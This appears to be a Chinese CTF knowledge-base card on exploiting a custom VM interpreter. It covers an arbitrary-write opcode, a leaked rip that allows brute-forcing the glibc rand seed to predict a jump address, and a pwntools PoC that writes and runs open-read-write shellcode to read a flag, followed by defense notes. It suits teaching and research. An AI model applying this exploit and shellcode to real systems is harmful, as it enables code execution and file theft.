---
id: ctf-pwn-vm-arbitrary-write-rand-seed-bruteforce-orw-shellcode
title: VM 解释器任意写 + 随机跳转：用泄露的 rip 爆破 libc rand 种子预测 V 跳转地址，写入 ORW shellcode 执行
type: scenario
domain: ctf
path: ctf/pwn
technique: vm-arbitrary-write-rand-seed-bruteforce-jump-shellcode-orw
tags:
- pwn
- vm
- opcode
- arbitrary-write
- prng
- srand
- brute-force
- shellcode
- orw
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1129
  verified_at: '2026-12-13T07:21:29+08:00'
  notes: 已通读原文全文并核对EXP；rand三次合成页地址、srand种子0到0x1000000枚举匹配rip、PW写ORW到cmd后V跳转与原文一致；已修正openat的rdx为0即O_RDONLY；原文无图片
url: /docs/ctf/pwn/ctf-pwn-vm-arbitrary-write-rand-seed-bruteforce-orw-shellcode/
draft: false
kb_aliases:
- signin_vm
- VM 随机跳转爆破
- W 任意写 opcode
- rand 地址预测
- VM 写入 shellcode
---

## 一句话结论

当 VM 题的解释器把指令中的地址字段直接当作宿主机内存地址（`W` opcode 可写任意地址、`V` opcode 可跳到任意地址），而跳转目标由 `rand()` 生成并恰好被程序打印出来时，可以用同版本 libc 枚举 `srand` 种子复现第一个随机地址、与泄露的 `rip` 匹配，从而预测后续所有随机地址；再用 `P`/`W` 把 `openat+read+write` 的 ORW shellcode 写到预测出的 `V` 目标处，最后 `V` 跳过去读 flag。

## 原理

- 目标程序用三次 `rand()` 合成一个页对齐地址：`v2 = rand() % 1131796; v0 = rand(); return ((v2 + (v2 ^ v0) + rand()) >> 4) << 12`。同一次运行中，栈、BSS、跳转命令等地址依次由同一伪随机序列生成。
- glibc 的 `rand()` 是确定性 LCG，`srand(seed)` 完全决定序列；只要知道一个输出（或由输出推导的值），就可以在本地用同版本 libc 枚举种子空间，找到使本地序列复现该值的种子。题目把 `rip`（第一个随机地址）打印给选手，等于提供了种子爆破的比对点（文中枚举 0..0x1000000，0x1000000 次内命中）。
- 命中种子后，在本地继续调用同样次数的 `rand()`，即可得到后续生成的 `bss`/栈/`cmd` 地址——这些正是 VM 指令将要使用的地址。
- VM 解释器本身提供所需原语：`P` 把立即数写入寄存器；`W` 把寄存器值写到指令携带的地址（实现近似 `**&inst->addr = reg[...]`，即对指令地址字段双重解引用后写入，等价任意地址写）；`V` 跳到目标地址。于是无需内存破坏漏洞，用合法的 VM 指令就能把 shellcode 字节写到预测出的跳转地址。
- shellcode 用 `openat`（`rax=0x101`、`rdi=-100` 即 AT_FDCWD、`rsi=cmd+0x100` 处写入的 `flag\0`、`rdx=0` 即 O_RDONLY）打开文件，`read(0, cmd+0x500, 0x30)` 读入，`write(1, cmd+0x500, 0x30)` 输出；最后一条 `V` 指令跳到 `cmd`。
- 本质：随机化只有在种子/输出不可预测时才构成缓解；泄露一个 PRNG 输出即可把“随机地址”变成“可计算地址”，而 VM 自身的写与跳转 opcode 提供了等价于任意写 + 任意跳转的攻击面。

## 触发条件

- VM 解释器把指令/操作数中的地址当作宿主机指针使用（无内存隔离、无地址白名单），存在任意地址写（如 `W`）与间接跳转（如 `V`）opcode。
- 跳转或写入目标由 `rand()` 一类可复现 PRNG 生成，且种子空间可枚举，或程序泄露了任一由该序列生成的值（本例打印 `rsp/rip/bss`）。
- 本地能使用与目标相同版本的 libc（`ctypes.CDLL` 调 `srand/rand` 复现）。
- VM 指令流可由攻击者构造（P/W/V 参数可控），且寄存器数量/指令长度足够写入一段短 shellcode。

## 利用步骤

1. 逆向量化 VM 指令格式（opcode 字符、寄存器编号、地址字段、立即数字段）与 `rand()` 地址生成函数，确认 `W` 的任意写语义与 `V` 的跳转语义。
2. 记录程序泄露的 `rip`（第一个随机地址）与 `rsp`/`bss` 输出。
3. 本地用同版本 libc 枚举种子：`for i in range(0x1000000): srand(i); if getv() == rip:` 命中后继续调用 `getv()` 得到后续地址，取出 `V` 跳转目标 `cmd`。
4. 用 `P` 把 shellcode 每个 8 字节块装入寄存器，再用 `W` 写到 `cmd` 起始处；同样的方式把 `flag\0` 写到 `cmd+0x100`。
5. 构造 `V` 指令跳到 `cmd`；shellcode 以 `openat` 打开 `cmd+0x100` 的路径、`read` 到 `cmd+0x500`、`write` 到 stdout，输出 flag。
6. 若爆破无命中，检查 libc 版本、`getv()` 的求值顺序（`rand()` 调用次序/取模位置）以及种子范围。

## PoC

```python
from pwn import *
from ctypes import CDLL
clibc = CDLL('libc.so.6')          # 与目标同版本

def getv():
    v2 = clibc.rand() % 1131796
    v0 = clibc.rand()
    return ((v2 + (v2 ^ v0) + clibc.rand()) >> 4) << 12

# 从程序输出读 rsp / rip / bss
rip = int(p.recvline().split(b'0x')[1], 16)
for i in range(0x1000000):
    clibc.srand(i)
    if rip == getv():          # 第一个随机地址与泄露的 rip 匹配
        bss   = getv()         # 继续同一序列，预测后续地址
        stack = getv()
        cmd   = getv()         # V 跳转目标
        break

shellcode = asm('''
    xor rdi, rdi
    sub rdi, 100                 /* AT_FDCWD */
    mov rsi, {path}
    mov rax, 0x101               /* openat */
    xor rdx, rdx
    xor r10, r10
    syscall
    mov rdi, 0
    mov rsi, {buf}
    mov rdx, 0x30
    mov rax, 0
    syscall
    mov rdi, 1
    mov rsi, {buf}
    mov rdx, 0x30
    mov rax, 1
    syscall
'''.format(path=cmd+0x100, buf=cmd+0x500), arch='amd64')

# 用 P/W 写 shellcode 与 "flag\0" 到 cmd / cmd+0x100，最后 V 跳到 cmd
send_vm_program(write_data(shellcode.ljust(0x100, b'\x00') + b'flag\x00', cmd)
                + add_opcode(b'V', cmd))
```

## 变体与关联

- PRNG 换成 `random()`/MT19937/xorshift 时思路相同：找到一个已知输出，枚举/恢复状态后预测后续地址；种子空间大时用状态恢复而不是暴力。
- 若没有泄露随机值，可尝试按时间种子（`time(0)`）同步或在地址碰撞/可猜测范围内布局 NOP sled 提高命中率。
- 若 VM 没有任意写 opcode，但跳转目标可预测，可把已有数据区当作 ROP/数据源，或寻找解释器内存破坏漏洞配合本卡的地址预测。
- 关联：[[ctf-pwn-custom-vm-opcode-native-memory-got-restart-onegadget]]（VM opcode 直接操作宿主机内存的另一形态）、[[crypto-prng-glibc-rand-small-seed-bruteforce]]（同版本 libc 逐种子复现方法）、[[ctf-pwn-srand-time-rand-sequence-prediction]]（以已知输出反推种子的应用）。
- 边界：解释器若对地址字段做边界检查/沙箱映射，`W`/`V` 不能触达宿主机执行内存；种子空间过大且无输出泄露时爆破不可行。

## 检测与防御

- 防御：VM 内存模型与宿主机内存隔离（地址必须经过映射表校验，禁止指令直接携带宿主机指针）；跳转目标限制在代码段内；PRNG 改用密码学安全随机源；不要打印内部地址（rsp/rip/bss）。
- 检测（CTF/研究环境）：输入中出现大量 `P`/`W` 写入同一页、随后 `V` 跳到刚写入的区域；短时间大量重连尝试（种子爆破）；输出结构中 rsp/rip/bss 泄露被直接用于地址计算。
